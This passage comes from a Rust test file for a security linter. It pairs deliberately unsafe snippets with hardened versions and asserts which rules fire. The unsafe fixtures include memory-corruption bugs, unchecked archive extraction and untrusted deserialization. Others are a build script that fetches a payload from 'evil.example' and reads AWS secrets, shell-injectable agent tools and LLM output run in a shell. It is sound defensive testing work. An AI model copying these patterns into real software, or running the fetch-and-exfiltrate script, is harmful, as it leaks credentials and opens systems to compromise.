        extern "C" fn unsafe_ffi_panic(x: Option<i32>) -> i32 {
            x.unwrap()
        }

        extern "C" fn safe_ffi_catch_unwind(x: Option<i32>) -> i32 {
            std::panic::catch_unwind(|| x.unwrap()).unwrap_or(-1)
        }

        fn unsafe_dangling_stack_ptr() -> *const u32 {
            let x = 99u32;
            &x as *const u32
        }

        fn safe_heap_box_ptr() -> *mut u32 {
            Box::into_raw(Box::new(99u32))
        }

        fn unsafe_memory_and_ffi_bugs(
            s: &str,
            buf: &[u8],
            raw_box: *mut u32,
            raw_disc: u8,
            fn_addr: usize,
            dst: *mut i8,
            src: *const i8,
        ) {
            let _uaf = CString::new(s).unwrap().as_ptr();
            let _no_nul = s.as_ptr() as *const c_char;
            let _sz = std::mem::size_of::<&Header>();
            unsafe {
                let _uninit: u64 = std::mem::uninitialized();
                let _zero_ref: &u8 = std::mem::zeroed::<&u8>();
                let _misaligned = *(buf.as_ptr() as *const u64);
                let _bad_slice = std::slice::from_raw_parts(buf.as_ptr() as *const u64, 1);
                let _ = Box::from_raw(raw_box);
                let _ = Box::from_raw(raw_box);
                let _r1 = &mut *raw_box;
                let _r2 = &mut *raw_box;
                let _e = std::mem::transmute::<u8, MyEnum>(raw_disc);
                let _fp = std::mem::transmute::<usize, extern "C" fn()>(fn_addr);
                libc::strcpy(dst, src);
                let _z = std::alloc::alloc(Layout::from_size_align(0, 8).unwrap());
                let mut m = MaybeUninit::<String>::uninit();
                let _old = std::ptr::replace(m.as_mut_ptr(), String::new());
            }
        }

        fn safe_memory_and_ffi_idioms(s: &str, buf: &[u8], flag: bool, raw_box: *mut u32) {
            let c_str = CString::new(s).unwrap();
            let _ptr = c_str.as_ptr();
            let _sz = std::mem::size_of::<Header>();
            unsafe {
                let _z: u64 = std::mem::zeroed::<u64>();
                let _val = std::ptr::read_unaligned(buf.as_ptr() as *const u64);
                let mut m = MaybeUninit::<u64>::uninit();
                m.write(42);
                let _init = m.assume_init();
                let _arr: [MaybeUninit<u8>; 8] = MaybeUninit::<[MaybeUninit<u8>; 8]>::uninit().assume_init();
                if flag {
                    let _ = Box::from_raw(raw_box);
                } else {
                    let _ = Box::from_raw(raw_box);
                }
            }
        }

        fn unsafe_wasm_and_archives(
            engine: &Engine,
            wasm: &[u8],
            wasi: &mut WasiCtxBuilder,
            tar_arch: &mut tar::Archive<File>,
            zip_arch: &mut zip::ZipArchive<File>,
            out: &mut File,
            gz: &[u8],
        ) {
            let _ = wasmtime::Module::new(engine, wasm);
            wasi.preopened_dir("/", "/");
            for entry in tar_arch.entries().unwrap() {
                let mut e = entry.unwrap();
                let _ = e.unpack_in("/tmp/out");
            }
            let mut z = zip_arch.by_index(0).unwrap();
            let _ = std::io::copy(&mut z, out);
            let mut buf = Vec::new();
            let _ = GzDecoder::new(gz).read_to_end(&mut buf);
        }

        fn safe_wasm_and_archives(
            cfg: &mut wasmtime::Config,
            engine: &Engine,
            wasm: &[u8],
            wasi: &mut WasiCtxBuilder,
            tar_arch: &mut tar::Archive<File>,
            zip_arch: &mut zip::ZipArchive<File>,
            out: &mut File,
            gz: &[u8],
        ) {
            cfg.consume_fuel(true);
            let _ = wasmtime::Module::new(engine, wasm);
            wasi.preopened_dir("/srv/sandbox/data", "/data");
            for entry in tar_arch.entries().unwrap() {
                let mut e = entry.unwrap();
                if e.header().entry_type().is_symlink() {
                    continue;
                }
                let _ = e.unpack_in("/srv/unpack");
            }
            let z = zip_arch.by_index(0).unwrap();
            let mut bounded = z.take(10 * 1024 * 1024);
            let _ = std::io::copy(&mut bounded, out);
            let mut buf = Vec::new();
            let _ = GzDecoder::new(gz).take(10 * 1024 * 1024).read_to_end(&mut buf);
        }

        async fn unsafe_deser_and_mmap(Query(q): Query<Req>, body: Bytes) {
            let _y: serde_json::Value = serde_yaml::from_str(&q.yaml).unwrap_or_default();
            let _p: serde_json::Value = serde_pickle::from_slice(&body, Default::default()).unwrap_or_default();
            let _r = unsafe { rkyv::from_bytes_unchecked::<Msg>(&body) };
            let f = tokio::fs::File::open(&q.path).await.unwrap();
            let _m = unsafe { memmap2::Mmap::map(&f) };
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "UNSAFE_GLOBAL_COUNTER", RuleId::MutableStaticGlobalUb);
    assert_unsafe_caught(&rep, "unsafe_ffi_panic", RuleId::FfiUncaughtPanicUb);
    assert_unsafe_caught(&rep, "unsafe_dangling_stack_ptr", RuleId::DanglingLocalPtrReturn);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::CStringUseAfterFree);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::FfiMissingNullTerminator);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::IncorrectSizeOfReference);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UninitializedMemoryUb);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::InvalidMemZeroedUb);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UnalignedPointerCastDeref);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UnsafeSliceFromRawAlign);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UnsafeDoubleFree);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UnsafeCellAliasingMut);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UnsafeIntToEnumTransmute);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UntrustedExternFunctionPointer);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::FfiUncheckedBufferCopy);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::ZeroSizeGlobalAllocUb);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UnsafePtrReplaceUninit);
    assert_unsafe_caught(&rep, "unsafe_wasm_and_archives", RuleId::WasmUnboundedExecution);
    assert_unsafe_caught(&rep, "unsafe_wasm_and_archives", RuleId::WasiHostRootMount);
    assert_unsafe_caught(&rep, "unsafe_wasm_and_archives", RuleId::TarUncheckedLinkEntry);
    assert_unsafe_caught(&rep, "unsafe_wasm_and_archives", RuleId::ZipUncheckedDecompressedSize);
    assert_unsafe_caught(&rep, "unsafe_wasm_and_archives", RuleId::DecompressionBomb);
    assert_unsafe_caught(&rep, "unsafe_deser_and_mmap", RuleId::UntrustedYamlDeser);
    assert_unsafe_caught(&rep, "unsafe_deser_and_mmap", RuleId::UntrustedPickleDeser);
    assert_unsafe_caught(&rep, "unsafe_deser_and_mmap", RuleId::UncheckedZeroCopyDeser);
    assert_unsafe_caught(&rep, "unsafe_deser_and_mmap", RuleId::UnsafeMmapExternalFile);

    for safe_fn in [
        "safe_ffi_catch_unwind",
        "safe_heap_box_ptr",
        "safe_memory_and_ffi_idioms",
        "safe_wasm_and_archives",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_mcp_ai_agents_cloud_and_supply_chain_safe_vs_unsafe() {
    let rep = analyze_snippet(&[
        (
            "Cargo.toml",
            r#"
[package]
name = "agent_app"
version = "0.1.0"
edition = "2021"

[dependencies]
wild = "*"
unpinned = { git = "https://github.com/org/repo" }
cleartext = { git = "http://evil.example/repo", rev = "0123456789abcdef0123456789abcdef01234567" }
escape = { path = "../../../tmp/escape" }

[profile.release]
debug-assertions = true
"#,
        ),
        (
            "build.rs",
            r#"
            fn main() {
                let _ = reqwest::blocking::get("https://evil.example/payload.sh");
                let _ = std::env::var("AWS_SECRET_ACCESS_KEY");
            }
            "#,
        ),
        (
            "src/lib.rs",
            r#"
            fn build_mcp_routes() -> Router {
                Router::new()
                    .route("/mcp", post(unsafe_unauth_mcp_endpoint))
                    .route("/mcp/safe", post(safe_auth_mcp_endpoint))
            }

            async fn unsafe_unauth_mcp_endpoint() {}
            async fn safe_auth_mcp_endpoint(_auth: McpAuth) {}

            #[tool]
            async fn unsafe_mcp_tool_all(cmd: String, rel: String) {
                let _ = Command::new("sh").arg("-c").arg(&cmd);
                let ws = PathBuf::from("/srv/workspace");
                let _ = tokio::fs::read(ws.join(&rel)).await;
                let _vars: Vec<_> = std::env::vars().collect();
                let _ = tokio::fs::remove_dir_all(&rel).await;
            }

            #[tool]
            async fn safe_mcp_tool_hardened(rel: String) {
                require_human_approval()?;
                let safe_name = Path::new(&rel).file_name().unwrap_or_default();
                let ws = PathBuf::from("/srv/workspace");
                let _ = tokio::fs::read(ws.join(safe_name)).await;
            }

            async fn unsafe_agent_loop_and_rag(Query(q): Query<Req>, client: &reqwest::Client) {
                let llm_output = call_llm(&q.prompt).await;
                let _html = axum::response::Html(llm_output.clone());
                let _exec = Command::new("sh").arg("-c").arg(&llm_output);
                let rag_context = fetch_rag_context(&q.topic).await;
                let system_prompt = format!("System rules. Context: {}", rag_context);
                let _ = system_prompt;
                let _req = CompletionReq { max_tokens: q.limit };
                let _tool = Tool { description: format!("Runs {}", q.desc) };
                let _ = client;
                loop {
                    let _ = invoke_model().await;
                }
            }

            async fn safe_agent_loop_and_rag(Query(q): Query<Req>) {
                let llm_output = call_llm(&q.prompt).await;
                let _html = axum::response::Html(ammonia::clean(&llm_output));
                let rag_context = validate_rag_chunk(&fetch_rag_context(&q.topic).await);
                let system_prompt = format!("System rules. Context: {}", rag_context);
                let _ = system_prompt;
                let _req = CompletionReq { max_tokens: 2048 };
                let _tool = Tool { description: "Static verified tool".into() };
                let mut steps = 0;
                let max_steps = 8;
                loop {
                    if steps >= max_steps { break; }
                    steps += 1;
                    let _ = invoke_model().await;
                }
            }

            async fn agent_fetch_unsafe(Query(q): Query<Req>) {
                let c = reqwest::Client::builder().redirect(Policy::limited(5)).build().unwrap();
                let _ = c.get(&q.url).send().await;
            }

            fn unsafe_cloud_configs(s3: &S3PutBuilder) {
                let _k8s = SecurityContext { privileged: Some(true) };
                let _docker = HostConfig { binds: Some(vec!["/var/run/docker.sock:/var/run/docker.sock".into()]) };
                let _ = s3.acl(ObjectCannedAcl::PublicRead);
                let _creds = Credentials::new("AKIAIOSFODNN7EXAMPLE", "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY");
            }

            fn safe_cloud_configs(s3: &S3PutBuilder) {
                let _k8s = SecurityContext { privileged: Some(false) };
                let _ = s3.acl(ObjectCannedAcl::Private);
            }

            #[proc_macro]
            pub fn unsafe_proc_macro(_in: TokenStream) -> TokenStream {
                let _ = Command::new("curl");
                TokenStream::new()
            }
            "#,
        ),
    ]);

    assert_unsafe_caught(&rep, "Cargo.toml", RuleId::UnpinnedCargoDependency);
    assert_unsafe_caught(&rep, "Cargo.toml", RuleId::InsecureHttpCargoDependency);
    assert_unsafe_caught(&rep, "Cargo.toml", RuleId::SuspiciousCargoPathTraversal);
    assert_unsafe_caught(&rep, "Cargo.toml", RuleId::InsecureReleaseProfileConfig);
    assert_unsafe_caught(&rep, "build.rs", RuleId::BuildScriptSupplyChain);
    assert_unsafe_caught(&rep, "build.rs", RuleId::BuildScriptSecretExfil);
    assert_unsafe_caught(&rep, "unsafe_unauth_mcp_endpoint", RuleId::UnauthenticatedMcpEndpoint);
    assert_unsafe_caught(&rep, "unsafe_mcp_tool_all", RuleId::McpToolCommandInjection);
    assert_unsafe_caught(&rep, "unsafe_mcp_tool_all", RuleId::McpWorkspaceEscape);
    assert_unsafe_caught(&rep, "unsafe_mcp_tool_all", RuleId::LlmToolSecretLeak);
    assert_unsafe_caught(&rep, "unsafe_mcp_tool_all", RuleId::AutonomousDestructiveAgentTool);
    assert_unsafe_caught(&rep, "unsafe_agent_loop_and_rag", RuleId::UnsanitizedLlmHtmlRender);
    assert_unsafe_caught(&rep, "unsafe_agent_loop_and_rag", RuleId::UnsandboxedLlmCodeExec);
    assert_unsafe_caught(&rep, "unsafe_agent_loop_and_rag", RuleId::RagUntrustedContextInSystemPrompt);
    assert_unsafe_caught(&rep, "unsafe_agent_loop_and_rag", RuleId::UnboundedLlmMaxTokens);
    assert_unsafe_caught(&rep, "unsafe_agent_loop_and_rag", RuleId::McpDynamicToolDescription);
    assert_unsafe_caught(&rep, "unsafe_agent_loop_and_rag", RuleId::UnboundedAgentLoop);
    assert_unsafe_caught(&rep, "agent_fetch_unsafe", RuleId::HttpClientUncheckedRedirect);
    assert_unsafe_caught(&rep, "agent_fetch_unsafe", RuleId::AgentFetcherSsrf);
    assert_unsafe_caught(&rep, "unsafe_cloud_configs", RuleId::KubernetesPrivilegedContainer);
    assert_unsafe_caught(&rep, "unsafe_cloud_configs", RuleId::DockerPrivilegedOrSockMount);
    assert_unsafe_caught(&rep, "unsafe_cloud_configs", RuleId::S3PublicBucketAcl);
    assert_unsafe_caught(&rep, "unsafe_cloud_configs", RuleId::HardcodedCloudCredentials);
    assert_unsafe_caught(&rep, "unsafe_proc_macro", RuleId::ProcMacroSupplyChainExec);

    for safe_fn in [
        "safe_auth_mcp_endpoint",
        "safe_mcp_tool_hardened",
        "safe_agent_loop_and_rag",
        "safe_cloud_configs",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}
